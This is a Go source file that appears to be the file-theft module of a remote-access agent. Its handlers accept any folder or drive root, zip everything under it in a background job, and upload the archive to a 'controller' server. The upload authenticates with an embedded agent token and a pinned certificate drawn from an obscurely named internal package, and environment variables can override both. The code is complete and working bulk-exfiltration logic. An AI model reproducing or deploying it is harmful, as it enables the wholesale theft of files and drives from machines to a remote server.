package x

import (
	"archive/zip"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"io/fs"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"

	cc "github.com/kittymeow0x0/gojason/internal/p/k/g/c"
)

type zjob struct {
	id      string
	status  string
	name    string
	url     string
	size    int64
	err     string
	created time.Time
}

var (
	zmu   sync.Mutex
	zjobs = make(map[string]*zjob)
	zseq  uint64
)

func newZID() string {
	zmu.Lock()
	zseq++
	seq := zseq
	zmu.Unlock()
	return fmt.Sprintf("%d-%d", os.Getpid(), seq)
}

func zipName(root string) string {
	clean := filepath.Clean(root)
	vol := filepath.VolumeName(clean)
	if clean == vol+string(filepath.Separator) {
		name := strings.Trim(vol, `:\/`)
		if name == "" {
			name = "drive"
		}
		return name + ".zip"
	}
	base := filepath.Base(clean)
	if base == "" || base == "." || base == string(filepath.Separator) {
		base = "folder"
	}
	return base + ".zip"
}

func (a *wb) zipStart(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet && r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	root := strings.TrimSpace(r.URL.Query().Get("path"))
	if root == "" {
		http.Error(w, "missing path", http.StatusBadRequest)
		return
	}
	root = filepath.Clean(root)
	fi, err := os.Stat(root)
	if err != nil || !fi.IsDir() {
		http.Error(w, "not a folder", http.StatusBadRequest)
		return
	}
	id := newZID()
	j := &zjob{id: id, status: "working", name: zipName(root), created: time.Now()}
	zmu.Lock()
	for k, old := range zjobs {
		if old.status != "working" && time.Since(old.created) > time.Hour {
			delete(zjobs, k)
		}
	}
	zjobs[id] = j
	zmu.Unlock()
	go a.zipRun(j, root)
	wj(w, map[string]any{"id": id, "name": j.name})
}

func (a *wb) zipStatus(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	id := strings.TrimSpace(r.URL.Query().Get("id"))
	zmu.Lock()
	j := zjobs[id]
	if j == nil {
		zmu.Unlock()
		http.Error(w, "unknown job", http.StatusNotFound)
		return
	}
	out := map[string]any{
		"id":     j.id,
		"status": j.status,
		"name":   j.name,
		"url":    j.url,
		"size":   j.size,
		"error":  j.err,
	}
	zmu.Unlock()
	wj(w, out)
}

func (a *wb) zipRun(j *zjob, root string) {
	tmp, err := os.CreateTemp("", "rhzip-*.zip")
	if err != nil {
		zset(j, "error", "", 0, err.Error())
		return
	}
	tmpPath := tmp.Name()
	defer os.Remove(tmpPath)
	zw := zip.NewWriter(tmp)
	clean := filepath.Clean(root)
	prefix := ""
	vol := filepath.VolumeName(clean)
	if clean != vol+string(filepath.Separator) {
		prefix = filepath.Base(clean) + "/"
	}
	walkErr := filepath.WalkDir(clean, func(p string, d fs.DirEntry, err error) error {
		if err != nil {
			return nil
		}
		if strings.EqualFold(filepath.Clean(p), filepath.Clean(tmpPath)) {
			return nil
		}
		if d.Type()&os.ModeSymlink != 0 {
			return nil
		}
		rel, rerr := filepath.Rel(clean, p)
		if rerr != nil || rel == "." {
			return nil
		}
		name := filepath.ToSlash(prefix + rel)
		info, ierr := d.Info()
		if ierr != nil {
			return nil
		}
		if d.IsDir() {
			hdr, herr := zip.FileInfoHeader(info)
			if herr != nil {
				return nil
			}
			hdr.Name = name + "/"
			if _, werr := zw.CreateHeader(hdr); werr != nil {
				return werr
			}
			return nil
		}
		in, oerr := os.Open(p)
		if oerr != nil {
			return nil
		}
		hdr, herr := zip.FileInfoHeader(info)
		if herr != nil {
			in.Close()
			return nil
		}
		hdr.Name = name
		hdr.Method = zip.Deflate
		out, cerr := zw.CreateHeader(hdr)
		if cerr != nil {
			in.Close()
			return cerr
		}
		_, copyErr := io.Copy(out, in)
		in.Close()
		if copyErr != nil {
			return copyErr
		}
		return nil
	})
	if walkErr != nil {
		zw.Close()
		tmp.Close()
		zset(j, "error", "", 0, walkErr.Error())
		return
	}
	if err := zw.Close(); err != nil {
		tmp.Close()
		zset(j, "error", "", 0, err.Error())
		return
	}
	if err := tmp.Close(); err != nil {
		zset(j, "error", "", 0, err.Error())
		return
	}
	fi, err := os.Stat(tmpPath)
	if err != nil {
		zset(j, "error", "", 0, err.Error())
		return
	}
	pid, err := uploadZip(tmpPath, j.name)
	if err != nil {
		zset(j, "error", "", 0, err.Error())
		return
	}
	zset(j, "done", "/dl/"+pid, fi.Size(), "")
}

func zset(j *zjob, status, dlURL string, size int64, errMsg string) {
	zmu.Lock()
	j.status = status
	j.url = dlURL
	j.size = size
	j.err = errMsg
	zmu.Unlock()
}

func ctlBase() string {
	base := strings.TrimRight(cc.ControllerURL, "/")
	if v := strings.TrimSpace(os.Getenv("R_CTL")); v != "" {
		base = strings.TrimRight(v, "/")
	}
	return base
}

func ctlToken() string {
	token := cc.AgentToken
	if v := strings.TrimSpace(os.Getenv("R_TOKEN")); v != "" {
		token = v
	}
	return token
}

func uploadZip(path, name string) (string, error) {
	f, err := os.Open(path)
	if err != nil {
		return "", err
	}
	defer f.Close()
	fi, err := f.Stat()
	if err != nil {
		return "", err
	}
	u := ctlBase() + "/sync/upload?name=" + url.QueryEscape(name)
	req, err := http.NewRequest(http.MethodPost, u, f)
	if err != nil {
		return "", err
	}
	req.ContentLength = fi.Size()
	req.Header.Set("Content-Type", "application/zip")
	req.Header.Set("X-Sync-Token", ctlToken())
	client := &http.Client{
		Timeout: 10 * time.Minute,
		Transport: &http.Transport{
			DialContext: (&net.Dialer{Timeout: 15 * time.Second}).DialContext,
			TLSClientConfig: &tls.Config{
				RootCAs:    cpool(cc.CertPEM),
				MinVersion: tls.VersionTLS12,
			},
		},
	}
	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
		return "", fmt.Errorf("upload status %d: %s", resp.StatusCode, strings.TrimSpace(string(b)))
	}
	var out struct {
		ID string `json:"id"`
	}
	if err := json.NewDecoder(io.LimitReader(resp.Body, 4096)).Decode(&out); err != nil {
		return "", err
	}
	if out.ID == "" {
		return "", fmt.Errorf("upload returned no id")
	}
	return out.ID, nil
}
